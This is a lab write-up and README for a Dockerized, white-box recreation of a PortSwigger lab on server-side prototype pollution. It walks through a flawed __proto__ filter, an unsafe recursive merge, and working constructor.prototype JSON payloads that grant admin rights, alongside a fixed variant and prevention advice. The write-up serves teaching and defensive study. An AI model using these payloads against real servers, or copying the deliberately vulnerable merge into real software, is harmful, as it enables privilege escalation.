# Lab: Bypassing flawed input filters for server-side prototype pollution

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Node.js/Express + Docker)
>
> **Original lab:** [Bypassing flawed input filters for server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side/lab-bypassing-flawed-input-filters-for-server-side-prototype-pollution)
> **Objective:** find a prototype pollution source that adds properties to the global `Object.prototype` **despite a filter that strips `__proto__`**, identify a gadget to escalate privileges, access the admin panel, and delete the user `carlos`.
> **Account:** `wiener:peter`

A hands-on, white-box recreation: instead of black-box clicking, you read the exact source that makes the lab solvable — the flawed key-sanitizing filter, the unsafe recursive merge and the prototype-chain gadgets — then reproduce the official solution byte-for-byte against your own containers.

---

## What the lab teaches

- **Server-side prototype pollution is blind — you need a detector.** The browser gives you no console, so PortSwigger's method is a *reflected setting*: Express' `res.json()` reads its `json spaces` setting via `app.get()`, which walks the prototype chain. Polluting `Object.prototype["json spaces"]` makes every JSON response indented — a free oracle that works on the very same response (the pollution happens before `res.json()` runs).
- **A blocklist that strips `__proto__` fixes nothing.** JavaScript has a second road to the same object: the `constructor` property of any object leads to `Object`, and `Object.prototype` *is* `Object.prototype`. The filter author forgot it, and the merge carries you straight there.
- **Gadget hunting.** The response contains `"isAdmin": false` although **no user object has an own `isAdmin` property** — it is inherited through the prototype chain. That is the privilege-escalation gadget: pollute `Object.prototype.isAdmin = true` and *every* user becomes an admin.
- **(white-box extra) Sloppy mode is load-bearing.** The merge's `dst[k] = dst[k] || {}` re-assigns the non-writable `prototype` property of the real `Object` constructor. That only survives because the module is **non-strict** — under `'use strict'` it throws `TypeError: Cannot assign to read only property 'prototype'` and the lab breaks. The real lab's Node app is equally non-strict.

---

## 1. TL;DR — run it

```bash
docker compose up -d --build
```

| Service | URL | What it runs |
|---|---|---|
| `lab` | http://localhost:4600 | **Vulnerable** server (`server.js`) — attack this one |
| `lab-secure` | http://localhost:4601 | **Fixed** server (`secure-server.js`) — compare, see the fix |

Log in at http://localhost:4600/login with `wiener:peter`, then submit the address form on **My account** — that is the `POST /my-account/change-address` request the whole lab pivots on.

```bash
docker compose logs -f lab          # watch the server-side merge happen
docker compose restart lab          # in-memory pollution reset - see note below
```

> ⚠ **Pollution is in-memory.** Like the real lab's *"Restart the lab"* banner button (PortSwigger ships it because testing for prototype pollution can break the app or the server), a restart resets everything: `docker compose restart lab`. The local build also offers `POST /reset` (same effect — restores users, sessions *and* `Object.prototype`), and the verify script calls it first, so the whole chain is replayable at any time.

**Version pins are deliberate.** `node:14-alpine` + `express` **4.17.1** (exact, no `^`): on newer Node/Express these gadgets are patched and the lab does not work. Do not "upgrade".

---

## 2. White-box: the vulnerable code

Everything below is in [`server.js`](server.js). First, the endpoint under attack:

```js
app.post('/my-account/change-address', (req, res) => {
    const user = getSession(req).user;
    if (!user) return res.status(401).json({ error: 'Not logged in' });

    const cleaned = stripUnsafeKeys(req.body);  // 1. flawed input filter
    merge(user, cleaned);                        // 2. vulnerable merge
                                                 // 3. detection sink below
    res.json({
        username: user.username, /* ... address fields ... */
        isAdmin: !!user.isAdmin                  // ← gadget read-out
    });
});
```

**The flawed input filter** — a blocklist that recursively strips *only* the literal key `__proto__`:

```js
function stripUnsafeKeys(obj) {
    if (Array.isArray(obj)) return obj.map(stripUnsafeKeys);
    if (obj !== null && typeof obj === 'object') {
        const out = {};
        for (const k of Object.keys(obj)) { if (k === '__proto__') continue; out[k] = stripUnsafeKeys(obj[k]); }
        return out;
    }
    return obj;
}
```

**The vulnerable merge** — copies every surviving key into the user object. The truthy-keep pattern `dst[k] = dst[k] || {}` is what makes the `constructor.prototype` path reach `Object.prototype`:

```js
function isMergeable(v) { return v !== null && typeof v === 'object' && !Array.isArray(v); }
function merge(dst, src) {
    for (const k of Object.keys(src)) {
        if (isMergeable(src[k])) { dst[k] = dst[k] || {}; merge(dst[k], src[k]); }
        else { dst[k] = src[k]; }
    }
}
```

Walk the `constructor` payload by hand and the pollution is obvious:

```
merge(user, {"constructor": {"prototype": {"json spaces": 10}}})
  k = "constructor"  →  dst["constructor"] = user["constructor"] || {}   → the real Object (truthy, kept)
      merge(Object, {"prototype": {...}})
        k = "prototype"  →  Object["prototype"] = Object["prototype"] || {}   → the real Object.prototype
                                                                   (non-writable — assignment silently ignored, non-strict module)
            merge(Object.prototype, {"json spaces": 10})
              k = "json spaces"  →  Object.prototype["json spaces"] = 10   ← POLLUTED
```

And the two gadgets that read through the prototype chain afterwards:

```js
// gadget 1 (detector): res.json() indents by app.get('json spaces')
//                     → walked through the prototype chain → 10
// gadget 2 (escalation): no user object has an own isAdmin property
if (!session.user.isAdmin) return res.redirect(302, '/');   // GET /admin gate
```

The raw JSON body is parsed by `express.json()` — `JSON.parse` creates an **own** `"__proto__"` data property (it does not trigger the accessor), which is why `Object.keys(req.body)` sees it and the filter can strip it — and why the identical `__proto__` payload *does* pollute any unfiltered merge.

---

## 3. Step-by-step exploitation (mirrors the official solution)

Log in as `wiener:peter`, open **My account**, submit the address form once, and find the `POST /my-account/change-address` request in your proxy (Burp → HTTP history → send to Repeater). The body is flat JSON:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"..."}
```

### Step 1 — probe with `__proto__` (blocked)

Add a `__proto__` property to the JSON, with the `json spaces` detector:

```http
POST /my-account/change-address HTTP/1.1
Host: localhost:4600
Cookie: session=<your session>
Content-Type: application/json

{"address_line_1":"X","__proto__":{"json spaces":10}}
```

**Response: still compact.** The filter silently dropped the `__proto__` key, nothing was polluted. This "quietly ineffective" answer is itself a clue: something is actively cleaning your input — so look for a *different path* to the prototype.

### Step 2 — bypass via `constructor.prototype` (detection succeeds)

```http
POST /my-account/change-address HTTP/1.1
Host: localhost:4600
Cookie: session=<your session>
Content-Type: application/json

{"address_line_1":"X","constructor":{"prototype":{"json spaces":10}}}
```

**Response: indented with exactly 10 spaces** — the same response, because the pollution happens before `res.json()` runs:

```
{
          "username": "wiener",
          "firstname": "Peter",
          ...
          "isAdmin": false
}
```

`Object.prototype` is polluted. The filter was bypassed.

### Step 3 — identify the gadget

The response body includes an `"isAdmin": false` property. In the source you can see no user object ever sets `isAdmin` — the value is **inherited**. That is the gadget: poison the prototype and the property flips for everyone.

### Step 4 — escalate privileges

```http
POST /my-account/change-address HTTP/1.1
Host: localhost:4600
Cookie: session=<your session>
Content-Type: application/json

{"address_line_1":"X","constructor":{"prototype":{"isAdmin":true}}}
```

Response: `"isAdmin": true`. Refresh **My account** — an **Admin panel** link is now in the header for plain `wiener`.

### Step 5 — delete carlos

Browse to `/admin` (200 — the gate is open), press **Delete** on `carlos`
(`POST /admin/delete` → `username=carlos`), and the home page flips to
**"Solved - congratulations!"**.

Raw transcript of the whole chain: [evidence/raw-filter-bypass-transcript.txt](evidence/raw-filter-bypass-transcript.txt).

---

## 4. Verification

```bash
py tests\verify_filter_bypass.py
```

Pure-stdlib (`urllib` + `http.cookiejar`), no dependencies. It replays the full official chain against the live containers and asserts all 16 checkpoints — reset → login → `/admin` redirects → `__proto__` dropped (response compact) → `constructor.prototype` indents the response (`\n {10}"`) → `isAdmin: false` gadget → `constructor.prototype` `isAdmin:true` flips the response → admin panel 200 → carlos deleted → solved banner → and on the **secure** variant the same payloads do nothing (compact, `isAdmin: false`, `/admin` still redirects). JSON bodies with the polluted keys are sent as **raw strings**, exactly like Burp. It prints `RESULT: SOLVED` only when every assertion passed (non-zero exit otherwise) and regenerates the evidence transcript from the verified run.

---

## 5. Root cause & fix

**Root cause (two mistakes compounding):**

1. *Unsafe merge*: every key of a user-controlled JSON body is recursively merged into a server-side object — there is no reason for `sessionId`, `__proto__` or `constructor` to ever be treated as data of the user object.
2. *Blocklist sanitization*: the "fix" enumerates one dangerous key (`__proto__`) and misses its exact alias (`constructor` → `prototype`). Blocklists lose whenever the language offers two spellings for the same thing — and it does.

**Fix (implemented in [`secure-server.js`](secure-server.js), port 4601):** never merge arbitrary keys. The change-address handler copies **only the five known address fields**, and only when the value is a string:

```js
const ADDRESS_FIELDS = ['address_line_1', 'address_line_2', 'city', 'postcode', 'country'];

for (const field of ADDRESS_FIELDS) {
    const value = req.body[field];
    if (typeof value === 'string') user[field] = value;
}
```

No merge, nothing arbitrary reaches `Object.prototype`; `__proto__` / `constructor.prototype` payloads are simply ignored (the server logs the dropped keys).

| Attack input | Vulnerable (:4600) | Fixed (:4601) |
|---|---|---|
| `{"constructor":{"prototype":{"json spaces":10}}}` | response indented with 10 spaces | response stays compact |
| `{"constructor":{"prototype":{"isAdmin":true}}}` | `"isAdmin": true`, `/admin` 200 | `"isAdmin": false`, `/admin` 302 |
| `{"__proto__":{"json spaces":10}}` | dropped by the filter (no pollution) | dropped by the allowlist (no pollution) |

**PortSwigger's "Preventing vulnerabilities" guidance, applied in layers:**

- **Sanitize property keys** before any merge — and block *both* paths (`__proto__` *and* `constructor`), or better: use an **allowlist** of expected keys, as the fixed build does.
- **Prevent changes to prototype objects** — `Object.freeze(Object.prototype)` makes any pollution attempt fail loudly.
- **Prevent inheritance** — use null-prototype objects (`Object.create(null)`) as merge targets/sources, or a `Map` instead of plain objects, so injected keys cannot resolve through a chain at all.

---

## 6. References

- Original lab: [Bypassing flawed input filters for server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side/lab-bypassing-flawed-input-filters-for-server-side-prototype-pollution)
- Topic: [Server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side) — the *JSON spaces override* detector and *Bypassing input filters* sections
- Topic: [Preventing prototype pollution vulnerabilities](https://portswigger.net/web-security/prototype-pollution/preventing)
- Companion skill track: [Prototype pollution](https://portswigger.net/web-security/prototype-pollution) (JavaScript prototypes and inheritance)

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Bypassing flawed input filters for server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side/lab-bypassing-flawed-input-filters-for-server-side-prototype-pollution).*
